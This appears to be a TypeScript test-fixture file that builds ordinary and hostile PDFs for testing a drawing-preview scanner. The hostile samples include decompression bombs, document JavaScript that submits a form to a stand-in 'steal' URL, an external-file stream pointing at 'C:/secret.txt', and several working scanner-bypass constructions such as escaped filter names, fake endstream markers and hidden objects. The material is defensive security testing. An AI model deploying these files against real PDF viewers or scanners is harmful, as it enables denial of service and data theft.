/**
 * Small hand-built PDFs for the drawing-preview tests: ordinary drawings and
 * hostile ones (zip bombs, filter chains, embedded JavaScript, huge pages).
 */
import { deflateRawSync, deflateSync } from "node:zlib";

/** An object body, or a stream: its dictionary entries (without << >>) and data. */
export type PdfObject = string | { dict: string; data: Buffer };

/** Builds a PDF from numbered objects (1 = catalog); `updates` appends incremental-update sections. */
export function buildPdf(objects: PdfObject[], updates: PdfObject[][] = []): Buffer {
    const parts: Buffer[] = [Buffer.from("%PDF-1.7\n%\xe2\xe3\xcf\xd3\n", "latin1")];
    let length = parts[0].length;
    const push = (b: Buffer) => { parts.push(b); length += b.length; };
    const section = (objs: PdfObject[], firstNumber: number, prev?: number) => {
        const offsets: number[] = [];
        objs.forEach((o, i) => {
            offsets.push(length);
            const head = `${firstNumber + i} 0 obj\n`;
            if (typeof o === "string") push(Buffer.from(`${head}${o}\nendobj\n`, "latin1"));
            else push(Buffer.concat([Buffer.from(`${head}<< ${o.dict} /Length ${o.data.length} >>\nstream\n`, "latin1"), o.data, Buffer.from("\nendstream\nendobj\n")]));
        });
        const xrefAt = length;
        const rows = offsets.map((o) => `${String(o).padStart(10, "0")} 00000 n \n`).join("");
        const size = firstNumber + objs.length;
        push(Buffer.from(`xref\n${firstNumber === 1 ? "0" : String(firstNumber)} ${firstNumber === 1 ? objs.length + 1 : objs.length}\n${firstNumber === 1 ? "0000000000 65535 f \n" : ""}${rows}`
            + `trailer\n<< /Size ${size} /Root 1 0 R${prev !== undefined ? ` /Prev ${prev}` : ""} >>\nstartxref\n${xrefAt}\n%%EOF\n`, "latin1"));
        return xrefAt;
    };
    let prev = section(objects, 1);
    let next = objects.length + 1;
    for (const update of updates) {
        prev = section(update, next, prev);
        next += update.length;
    }
    return Buffer.concat(parts);
}

const catalog = (extra = "") => `<< /Type /Catalog /Pages 2 0 R ${extra} >>`;
const pages = `<< /Type /Pages /Kids [3 0 R] /Count 1 >>`;
const page = (w: number, h: number) => `<< /Type /Page /Parent 2 0 R /MediaBox [0 0 ${w} ${h}] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>`;
const font = `<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>`;
const flate = (content: string | Buffer) => ({ dict: "/Filter /FlateDecode", data: deflateSync(content) });

/** A drawing: lines and dimension labels on an A4 (or other) page, its content Flate-compressed. */
export function drawingPdf(options: { lines?: number; width?: number; height?: number } = {}): Buffer {
    const { lines = 200, width = 842, height = 595 } = options;
    let c = "0.5 w\n";
    let seed = 7;
    const rnd = () => (seed = (seed * 16807) % 2147483647) / 2147483647;
    for (let i = 0; i < lines; i++) c += `${(rnd() * width).toFixed(1)} ${(rnd() * height).toFixed(1)} m ${(rnd() * width).toFixed(1)} ${(rnd() * height).toFixed(1)} l S\n`;
    c += "BT /F1 12 Tf 40 40 Td (2714-1102 Plate) Tj ET\n";
    return buildPdf([catalog(), pages, page(width, height), flate(c), font]);
}

/** Opens with document JavaScript (OpenAction and the names tree) that would alert and submit a form. */
export function javascriptPdf(): Buffer {
    const js = `<< /S /JavaScript /JS (app.alert\\('x'\\); this.submitForm\\('http://example.invalid/steal'\\);) >>`;
    return buildPdf([catalog("/OpenAction 6 0 R /Names << /JavaScript << /Names [(a) 6 0 R] >> >>"), pages, page(595, 842), flate("BT /F1 24 Tf 100 700 Td (Hello) Tj ET\n"), font, js]);
}

/** A first page far bigger than PDF allows (scan passes; the renderer refuses). */
export const hugePagePdf = () => buildPdf([catalog(), pages, page(720_000, 720_000), flate("0 0 m 100 100 l S\n"), font]);

/** A content stream that inflates to `mb` megabytes of zeros. */
export const zipBombPdf = (mb = 100) => buildPdf([catalog(), pages, page(595, 842), flate(Buffer.alloc(mb * 1024 * 1024, 0x20)), font]);

/** A compressed object stream (ObjStm) holding a bomb: the objects inflate to `mb` megabytes. */
export function objectStreamBombPdf(mb = 80): Buffer {
    const filler = Buffer.alloc(mb * 1024 * 1024, 0x20);
    const objStm = { dict: "/Type /ObjStm /N 1 /First 4 /Filter /FlateDecode", data: deflateSync(Buffer.concat([Buffer.from("6 0 "), filler, Buffer.from("<< >>")])) };
    return buildPdf([catalog(), pages, page(595, 842), flate("0 0 m 10 10 l S\n"), font, objStm]);
}

/** A filter chain the scan can't vouch for: Flate then LZW. */
export const filterChainPdf = () => buildPdf([catalog(), pages, page(595, 842), { dict: "/Filter [/FlateDecode /LZWDecode]", data: deflateSync("whatever") }, font]);

/** An incremental update that adds a second page content stream (a bomb in the update when `bomb`). */
export function incrementalPdf(bomb = false): Buffer {
    const update: PdfObject[] = [bomb ? flate(Buffer.alloc(80 * 1024 * 1024, 0x20)) : flate("BT /F1 12 Tf 40 80 Td (rev B) Tj ET\n")];
    return buildPdf([catalog(), pages, page(842, 595), flate("0 0 m 400 300 l S\n"), font], [update]);
}

/** A stream with DecodeParms the scan doesn't know. */
export const oddParmsPdf = () => buildPdf([catalog(), pages, page(595, 842), { dict: "/Filter /FlateDecode /DecodeParms << /Predictor 12 /JBIG2Globals 9 0 R >>", data: deflateSync("0 0 m 1 1 l S\n") }, font]);

/** A stream whose data lives in another file (/F). */
export const externalStreamPdf = () => buildPdf([catalog(), pages, page(595, 842), { dict: "/F (C:/secret.txt)", data: Buffer.from("") }, font]);

/** An inline image compressed with LZW inside the page content. */
export const inlineLzwPdf = () => buildPdf([catalog(), pages, page(595, 842), flate("q 10 0 0 10 0 0 cm BI /W 1 /H 1 /CS /G /BPC 8 /F /LZW ID \x80\x0b\x60\x50 EI Q\n"), font]);

/** An encrypted file (its streams can't be checked). */
export const encryptedPdf = () => Buffer.from(buildPdf([catalog(), pages, page(595, 842), flate("0 0 m 1 1 l S\n"), font, "<< /Filter /Standard /V 1 /R 2 /O <00> /U <00> /P -4 >>"])
    .toString("latin1").replace("/Root 1 0 R", "/Root 1 0 R /Encrypt 6 0 R"), "latin1");

/** Not a PDF structure pdfjs can read. */
export const brokenPdf = () => Buffer.from("%PDF-1.7\n1 0 obj << /Type /Catalog /Pages 9 0 R >> endobj\ntrailer << /Root 1 0 R >>\n%%EOF");

// ---- Scan bypass attempts (security review of the drawing previews) ----

const bomb = (mb: number) => deflateSync(Buffer.alloc(mb * 1024 * 1024, 0x20));

/** (a) An escaped name: pdfjs reads /Fil#74er as /Filter, so the bomb inflates there. */
export const escapedNamePdf = (key = "/Fil#74er /FlateDecode") =>
    buildPdf([catalog(), pages, page(595, 842), { dict: key, data: bomb(100) }, font]);

/** (b) "stream" with no end of line after it (or a comment between the dictionary and "stream"). */
export function noEolPdf(comment = false): Buffer {
    const pdf = buildPdf([catalog(), pages, page(595, 842), { dict: "/Filter /FlateDecode", data: bomb(100) }, font]).toString("latin1");
    const at = pdf.indexOf("4 0 obj");
    const head = pdf.slice(at).replace(/>>\nstream\n/, comment ? ">> %x\nstream" : ">>\nstream");
    return Buffer.from(pdf.slice(0, at) + head, "latin1");
}

/** Adler-32 of some bytes (zlib's trailer). */
function adler32(data: Buffer): number {
    let a = 1, b = 0;
    for (let i = 0; i < data.length; i++) {
        a = (a + data[i]) % 65521;
        b = (b + a) % 65521;
    }
    return ((b << 16) | a) >>> 0;
}

/**
 * (c) An indirect /Length and a fake "endstream" inside the data: a zlib
 * stream whose first (stored) block holds "\nendstream\n", then a bomb.
 * Cut at the fake "endstream", only a few bytes would be checked.
 */
export function fakeEndstreamPdf(resolvable = true): Buffer {
    const fake = Buffer.from("\nendstream\n");
    const zeros = Buffer.alloc(100 * 1024 * 1024, 0x20);
    const stored = Buffer.concat([Buffer.from([0x00, fake.length & 0xff, fake.length >> 8, ~fake.length & 0xff, (~fake.length >> 8) & 0xff]), fake]);
    const trailer = Buffer.alloc(4);
    trailer.writeUInt32BE(adler32(Buffer.concat([fake, zeros])));
    const data = Buffer.concat([Buffer.from([0x78, 0x01]), stored, deflateRawSync(zeros), trailer]);
    const objects: PdfObject[] = [catalog(), pages, page(595, 842), "", font, resolvable ? String(data.length) : "(not a number)"];
    const built = buildPdf(objects).toString("latin1");
    const stream = Buffer.concat([Buffer.from("<< /Filter /FlateDecode /Length 6 0 R >>\nstream\n", "latin1"), data, Buffer.from("\nendstream")]);
    const at = built.indexOf("4 0 obj\n") + "4 0 obj\n".length;
    return Buffer.concat([Buffer.from(built.slice(0, at), "latin1"), stream, Buffer.from(built.slice(at), "latin1")]);
}

/** (d) Strings in the stream dictionary that hold << >> and "stream". */
export const stringInDictPdf = (value = "(>> stream\n<<) /Y <3e3e>") =>
    buildPdf([catalog(), pages, page(595, 842), { dict: `/X ${value} /Filter /FlateDecode`, data: bomb(100) }, font]);

/** zlib data made only of stored (uncompressed) blocks: the bytes appear in the raw data literally. */
function storedZlib(raw: Buffer): Buffer {
    const blocks: Buffer[] = [Buffer.from([0x78, 0x01])];
    for (let at = 0; at < raw.length || at === 0; at += 65535) {
        const chunk = raw.subarray(at, at + 65535);
        const last = at + 65535 >= raw.length;
        blocks.push(Buffer.from([last ? 1 : 0, chunk.length & 0xff, chunk.length >> 8, ~chunk.length & 0xff, (~chunk.length >> 8) & 0xff]), chunk);
        if (last) break;
    }
    const trailer = Buffer.alloc(4);
    trailer.writeUInt32BE(adler32(raw));
    return Buffer.concat([...blocks, trailer]);
}

/**
 * (e) A whole object (a Flate bomb stream) hidden inside another stream's
 * data, unfiltered or in stored deflate blocks: pdfjs can find it by
 * scanning the raw bytes when it rebuilds the object table.
 */
export function hiddenObjectPdf(outer: "raw" | "stored"): Buffer {
    const inner = bomb(100);
    const hidden = Buffer.concat([Buffer.from(`5 0 obj\n<< /Length ${inner.length} /Filter /FlateDecode >>\nstream\n`), inner, Buffer.from("\nendstream\nendobj\n")]);
    const stream = outer === "raw" ? { dict: "", data: hidden } : { dict: "/Filter /FlateDecode", data: storedZlib(hidden) };
    return buildPdf([catalog(), pages, page(595, 842), stream, font]);
}
